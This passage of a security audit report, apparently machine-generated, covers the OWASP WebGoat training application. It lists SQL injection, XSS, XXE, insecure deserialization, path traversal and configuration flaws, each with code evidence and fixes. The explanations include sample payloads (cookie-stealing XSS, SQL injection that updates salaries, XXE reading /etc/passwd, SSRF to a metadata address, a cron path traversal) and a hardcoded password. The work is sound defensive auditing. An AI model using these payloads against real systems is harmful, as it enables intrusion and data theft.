```java
"Could not parse: "
    + login_count
    + " to a number"
    + "<br> Your query was: "
    + queryString.replace("?", login_count))
```
- **Explanation**: The raw user-controlled `login_count` value (and, embedded in `queryString`, the `userid` value) is concatenated into HTML output (`<br>` tags are already being emitted) and returned in the `AttackResult` response, which the WebGoat UI renders as HTML. A request such as `login_count=<img src=x onerror=alert(document.cookie)>` is reflected unencoded into the response, enabling reflected XSS against users who are tricked into submitting a crafted request to the `/SqlInjection/assignment5b` endpoint. None of the output paths in this class (lines 57–61, 82, 87–90, 97, 104, 109–114) encode user input before returning it.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in user-controlled query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL string executed via `Statement.executeQuery()` with no parameterization or sanitization. An attacker can submit e.g. `name=Smith'--` to bypass the `auth_tan` check, or `name=' OR 1=1--` to dump all rows of the `employees` table, exfiltrating confidential data (salaries, TANs) from the database. Because the DB user's connection is updatable (`CONCUR_UPDATABLE`) and stacked/UNION payloads are possible depending on the backend, this can also lead to data modification. The fix is to use a `PreparedStatement` with bound parameters.

### [MEDIUM] Reflected/Stored XSS via unescaped query results and error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
for (int i = 1; i < (numColumns + 1); i++) {
  table.append("<td>" + results.getString(i) + "</td>");
}
```
- **Explanation**: Database values returned by the attacker-influenced query are concatenated into an HTML table without HTML encoding and returned in the response output. Combined with the SQL injection above (or any other write path into the `employees` table), an attacker can store payloads such as `<script>alert(1)</script>` in a column and have them executed in the browser of anyone viewing the lesson result (stored XSS). The same pattern exists for exception messages reflected back to the client at lines 89 and 95 (`e.getMessage()` may echo attacker-controlled SQL input), enabling reflected XSS. All dynamic values should be HTML-escaped before being placed in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation of user-controlled request parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult completed(@RequestParam String name, @RequestParam String auth_tan) {
  return injectableQueryIntegrity(name, auth_tan);
}

protected AttackResult injectableQueryIntegrity(String name, String auth_tan) {
  StringBuilder output = new StringBuilder();
  String queryInjection =
      "SELECT * FROM employees WHERE last_name = '"
          + name
          + "' AND auth_tan = '"
          + auth_tan
          + "'";
  ...
  statement.execute(queryInjection);
```
- **Explanation**: The HTTP request parameters `name` and `auth_tan` are concatenated directly into a SQL statement that is executed via `statement.execute(queryInjection)`. An attacker can supply a value such as `name = ' OR '1'='1` or `name = Smith' --` to bypass the `auth_tan` check, or inject arbitrary DML (e.g., `name = x'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A' --`) since the connection permits updates (`CONCUR_UPDATABLE`) and the statement is executed with `execute()`, allowing stacked/modify operations depending on the HSQLDB configuration. The injected query runs with the application's database credentials, allowing unauthorized reading and modification of employee data. The fix is to use a `PreparedStatement` with bound parameters for both values.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of untrusted XML via XStream (CVE-2013-7285 pattern)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw, attacker-supplied request parameter `payload` is passed directly to `XStream.fromXML()` on a default-configured `XStream` instance. No security framework is enabled (no `XStream.addPermission`/`denyTypes` hardening, which is required since XStream 1.4.10), so dynamic proxy-based gadget chains can be instantiated. This is the classic CVE-2013-7285 flaw: an attacker submits XML such as a `dynamic-proxy` element referencing `EventHandler`/`ProcessBuilder` to achieve **remote code execution** on the server. The string sanitization at lines 34–40 (removing `+`, `\r`, `\n`, and whitespace around `>`/`<`) does not mitigate this at all — the exploit payload does not require any of those characters. The `try/catch` and the `instanceof ContactImpl` check only run *after* `fromXML()` has already executed the gadget chain, so they cannot prevent exploitation. Impact: full server compromise (arbitrary command execution) from an unauthenticated POST to `/VulnerableComponents/attack1`.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded user input in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string that is returned to the client in the `output` field of the `AttackResult` (rendered by the browser). No HTML entity encoding or output sanitization is applied. An attacker can craft a URL such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<img+src=x+onerror=alert(document.cookie)>&field2=x` and get arbitrary JavaScript executed in the victim's browser session (session/cookie theft, actions performed as the victim). The only guard is the `XSS_PATTERN` denylist at line 31-34, which only matches literal `<script>alert(...)</script>` / `<script>console.log(...)</script>` strings and is trivially bypassed with event handlers (`onerror`, `onload`), `javascript:` URIs, `<svg>` payloads, or encoding tricks — confirming that blocklist-based input filtering is not a mitigation. The correct fix is context-aware output encoding (e.g., OWASP Java Encoder / `HtmlUtils.htmlEscape`) before embedding `field1` in the response.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) Injection via insecure XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled, raw XML body (`@RequestBody String commentStr`) and passes it to `comments.parseXml(commentStr, false)`. The `false` flag disables the secure/XXE-safe parsing mode (i.e., external entities and DTDs are not disabled), so an attacker can submit XML containing an external entity reference (e.g., `<!DOCTYPE ... <!ENTITY xxe SYSTEM "file:///XXE/<user>/secret.txt">`). The parser resolves the external entity, enabling arbitrary local file disclosure (blind/out-of-band XXE — the file contents can be exfiltrated to a server the attacker controls via an external DTD) and potentially SSRF against internal services. The parsed comment text is then reflected back or stored (`comments.addComment(...)`), which can also serve as a channel to leak read file contents. Impact: arbitrary file read on the server, internal network request forgery, and potential denial of service via entity expansion ("billion laughs").

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when external entity access is not disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    protected Comment parseXml(String xml, boolean securityEnabled)
        throws XMLStreamException, JAXBException {
      var jc = JAXBContext.newInstance(Comment.class);
      var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));

      var unmarshaller = jc.createUnmarshaller();
      return (Comment) unmarshaller.unmarshal(xsr);
    }
```
- **Explanation**: The XML parser is created with default `XMLInputFactory` settings whenever `securityEnabled` is `false` (the code comment even acknowledges this: "TODO fix me disabled for now"). With `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` unset, the parser resolves external entities. An attacker who controls the `xml` string passed to `parseXml` can submit a document containing a malicious DTD, e.g. `<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`, to read local files from the server, or reference internal network resources (`http://169.254.169.254/...`) to perform SSRF. Depending on the parser configuration, billion-laughs style entity expansion can also cause denial of service. The fix is to unconditionally set `ACCESS_EXTERNAL_DTD`, `ACCESS_EXTERNAL_SCHEMA` (and ideally disable DTD support entirely via `SUPPORT_DTD=false`) regardless of the flag.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled, raw XML request body (`@RequestBody String commentStr`) and parses it with `comments.parseXml(commentStr, false)`. The `false` argument disables secure XML processing (i.e., external entities and DTDs are not disabled in the underlying parser), so an attacker can supply a payload such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]><comment><text>&xxe;</text></comment>` to read local files (e.g., `/etc/passwd`, application configuration files with credentials), perform internal SSRF via `http://` entities, or trigger denial-of-service via entity expansion ("billion laughs"). The parsed result is stored in the comments cache and rendered back, allowing exfiltration of file contents. The `checkSolution` logic (checking for directory names like `usr`, `etc`, `var` in the comment text) confirms the intended exploit path is reading the local filesystem root.

### [LOW] Full stack trace of parsing exception returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: When XML parsing fails, the complete exception stack trace (including internal class names, file system paths, and underlying parser messages) is returned verbatim in the HTTP response. An attacker can use this to fingerprint the runtime environment, library versions, and file paths, and to refine XXE/file-read payloads (e.g., distinguishing between "file not found" and "permission denied" errors when probing the local filesystem).

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
@ResponseBody
public AttackResult createNewComment(
    @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
  String error = "";
  try {
    var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts arbitrary, attacker-controlled XML in the request body and passes it to `comments.parseXml(commentStr, false)` — the `false` argument disables secure processing of the XML parser (external entities/DTDs are not disabled). An attacker can submit a document with a malicious DTD containing external entities, e.g. `<!DOCTYPE ... <!ENTITY xxe SYSTEM "file:///etc/passwd">]>` to read local files, or use `http://` entities to perform blind SSRF and exfiltrate file contents to an attacker-controlled server (the bundled `/xxe/sampledtd` endpoint at line 82–89 even serves a ready-made DTD that reads a local file and sends its contents via an HTTP request, demonstrating the exploit path). Parsed entity content is reflected back through the stored comment, enabling direct file disclosure. Impact: local file read, SSRF, and potential internal network probing. The parser should be hardened (disallow DTDs/external entities) regardless of the lesson context.

### [LOW] Stack trace disclosure in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing attacker-supplied XML is caught and its full stack trace is returned verbatim in the HTTP response body. An attacker can trigger parse errors with malformed input to harvest internal class names, library versions, file system paths, and potentially embedded configuration details, facilitating further attacks (e.g., fingerprinting the XML parser to craft targeted XXE payloads). Errors should be logged server-side and a generic message returned to the client.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22 (also CWE-434)
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The uploaded file's `originalFilename` is attacker-controlled (it comes from the multipart `filename` field of the request, not from the user's session). `Path.resolve()` does not sanitize it: a filename such as `../../../../etc/cron.d/evil` (or an absolute path like `/tmp/evil.sh`, which `resolve` uses as-is) escapes the per-user directory `fileLocation/<username>` and lets an authenticated attacker write (or overwrite via `Files.deleteIfExists` + copy) arbitrary files anywhere the server process has permissions. Depending on deployment, this can be escalated to remote code execution by overwriting configuration files, startup scripts, or web-served resources. The fix is to normalize the filename with `StringUtils.getFilenameExtension`/`Paths.get(filename).getFileName()` and verify the resolved path still starts with the intended destination directory.

### [LOW] Filesystem location disclosure endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: This endpoint returns the server-side absolute filesystem path where uploaded files are stored. Combined with the path traversal above, it gives an attacker exact knowledge of the base directory to traverse from, making exploitation of the arbitrary file write more reliable. It also leaks internal directory structure to any caller able to reach the endpoint.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Unauthenticated file serving of the entire file server directory
- **File**: `src/main/java/org/owasp/webwolf/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-862
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler maps directly onto the whole configured file server directory (`webwolf.fileserver.location`) and is registered without any authorization check in this configuration (the added `UserInterceptor` only enriches the request with user context; it does not enforce authentication). Any file placed in that directory — e.g., files uploaded by users via WebWolf's upload functionality, which stores them under this root — is served by the static resource handler to any unauthenticated caller who knows or guesses the URL. This breaks per-user isolation of uploaded files: an attacker can retrieve other users' uploaded files (which in WebWolf exercises may include passwords, mail contents, or JWTs), leading to information disclosure. The handler should restrict access to the per-user subdirectory of the authenticated user and require authentication for `/files/**`.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder — passwords stored and compared in plaintext
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-87`
- **CWE**: CWE-261 (Improper Encoding of Output Escaping for password handling — specifically CWE-916/CWE-261 class of weak password storage; commonly mapped as CWE-261/Use of Weak Hash)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are compared as plaintext. Any user credential stored via `UserService` is persisted in cleartext, so a database leak, backup exposure, or log disclosure directly reveals every user's password. Spring Security explicitly marks this class as deprecated/unsafe for exactly this reason. An attacker with read access to the user store (or who can register an account and observe the stored value) obtains valid credentials for all accounts, defeating the authentication entirely.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application while state-changing endpoints are reachable, including unauthenticated ones (`auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll()` at line 44) and authenticated actions such as password reset flows (`/PasswordReset/**`) and account operations. An attacker can craft a page that causes a victim's browser to issue authenticated POST requests to WebWolf (session cookies are sent automatically, and no CSRF token is required), performing actions on behalf of the logged-in user — e.g., uploading malicious files into the victim's WebWolf mailbox or triggering password-reset email interactions.

### [MEDIUM] Unauthenticated file upload / mail endpoints allow anonymous abuse
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The POST endpoints `/files` and `/requests` are reachable without any authentication. Combined with the also-permitted GET on `/fileupload/**` and `/files/**` (lines 37–43), any anonymous attacker can upload arbitrary files into the application's storage and subsequently retrieve them via the unauthenticated GET route. This turns the server into an open file-hosting endpoint for malicious content (phishing payloads, malware distribution) and, depending on how filenames are handled by the upload handler, provides a direct attack surface for path traversal or stored-content abuse without requiring any credentials.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Spring Boot Actuator endpoints exposed (`env`, `configprops`)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over the web on the same port as the application (no separate management port is configured, and in Docker the bind address is `0.0.0.0` per the comment on line 46). The `env` endpoint returns all environment properties and configuration values, which include `WEBGOAT_KEYSTORE_PASSWORD`, `WEBGOAT_OAUTH_CLIENTSECRET`, database connection strings, and any other secrets supplied via environment variables. Unless Spring Security blocks `/actuator/**` (not shown here), an attacker with network access can read these secrets and pivot (e.g., decrypt the keystore, use the OAuth client secret). `health.show-details=always` additionally leaks internal infrastructure details (DB connectivity info) to unauthenticated users.

### [MEDIUM] Stack traces disclosed to clients on errors
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Configuring stack trace inclusion to `always` makes the Spring Boot error page return full Java stack traces to any client on any error, including unhandled exceptions. Stack traces reveal internal class names, package structure, library versions, file system paths, SQL fragments, and sometimes credential material embedded in messages. This information greatly facilitates exploitation of other flaws (e.g., identifying vulnerable dependency versions or crafting path/deserialization payloads).

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the hardcoded value `password` when the environment variable is not set. The keystore itself is shipped in the artifact (`classpath:goatkeystore.pkcs12`, line 13), so anyone with access to the deployed application (or the public source) can extract the private key of the default deployment. Combined with SSL being disabled by default (line 16, `WEBGOAT_SSLENABLED:false`), any deployment that enables TLS without overriding the password uses a key whose private material is effectively public, allowing impersonation/MITM of the TLS channel.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `login` endpoint is hardcoded directly in client-side JavaScript, which is delivered to and visible in every user's browser (view source / dev tools). Any attacker can extract the credential and authenticate to the `JWT/refresh/login` endpoint directly, bypassing the intended UI flow. Credentials must never be embedded in client-side code; authentication secrets should only be submitted by the user at runtime.

### [LOW] Session tokens stored in localStorage, readable by any injected script
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the page origin. Unlike `HttpOnly` cookies, `localStorage` offers no protection against cross-site scripting: a single XSS flaw anywhere in the application (or a compromised third-party script) allows an attacker to exfiltrate both tokens and hijack the session, with the refresh token enabling long-term access even after the access token expires.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via unsanitized `html()` injection of server feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values returned by the server in the AJAX response (`onSuccessResponse`, lines 120-121) are inserted directly into the DOM with jQuery `.html()`, which parses and executes embedded HTML/JavaScript. No sanitization or encoding is applied. Worse, `removeSlashesFromJSON()` (line 168) actively strips backslash escape sequences (`str.replace(/\\(.)/g, "$1")`), defeating any server-side escaping that relies on backslashes (e.g., escaped quotes or `\u003c`-style encodings), allowing an attacker to smuggle active content through. Any lesson/assignment endpoint that reflects user-supplied input in `feedback` or `output` (which is the norm for the assignment endpoints this view submits to) becomes a stored/reflected XSS sink: an attacker who can influence a lesson response (e.g., submitting `<img src=x onerror=alert(document.cookie)>` as an assignment field) executes arbitrary JavaScript in the session of any user viewing that lesson, enabling session hijacking or privileged actions within the application.

### [MEDIUM] XSS rendering raw error response text into the DOM
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:154-158`
- **CWE**: CWE-79
- **Evidence**:
```
onErrorResponse: function (data, b, c) {
    console.error(data);
	if (data.status == 403) {
		this.renderFeedback(data.responseText);
	}
```
- **Explanation**: On a 403 response, the raw `responseText` of the error is passed to `renderFeedback()`, which injects it via `.html()` (see the sink at line 173). If an attacker can cause the browser to issue a request whose 403 error body contains attacker-controlled content (e.g., a crafted request to a proxied endpoint or an endpoint echoing input in its error page), the response body is executed as HTML/JavaScript in the victim's session, resulting in reflected DOM-based XSS.

### [LOW] XSS sink in `showTestParam` injecting unencoded parameter into DOM
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:215-217`
- **CWE**: CWE-79
- **Evidence**:
```
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: `showTestParam` inserts its `param` argument into the lesson content area using `.html()` without any encoding. If this debugging/testing function is reachable with attacker-influenced input (e.g., via a modified lesson page, injected script, or future caller passing a URL/query parameter), it provides a direct DOM-XSS gadget. Even though it is labeled "for testing", shipping a raw `.html()` sink that concatenates an untrusted parameter is a concrete cross-site scripting weakness.
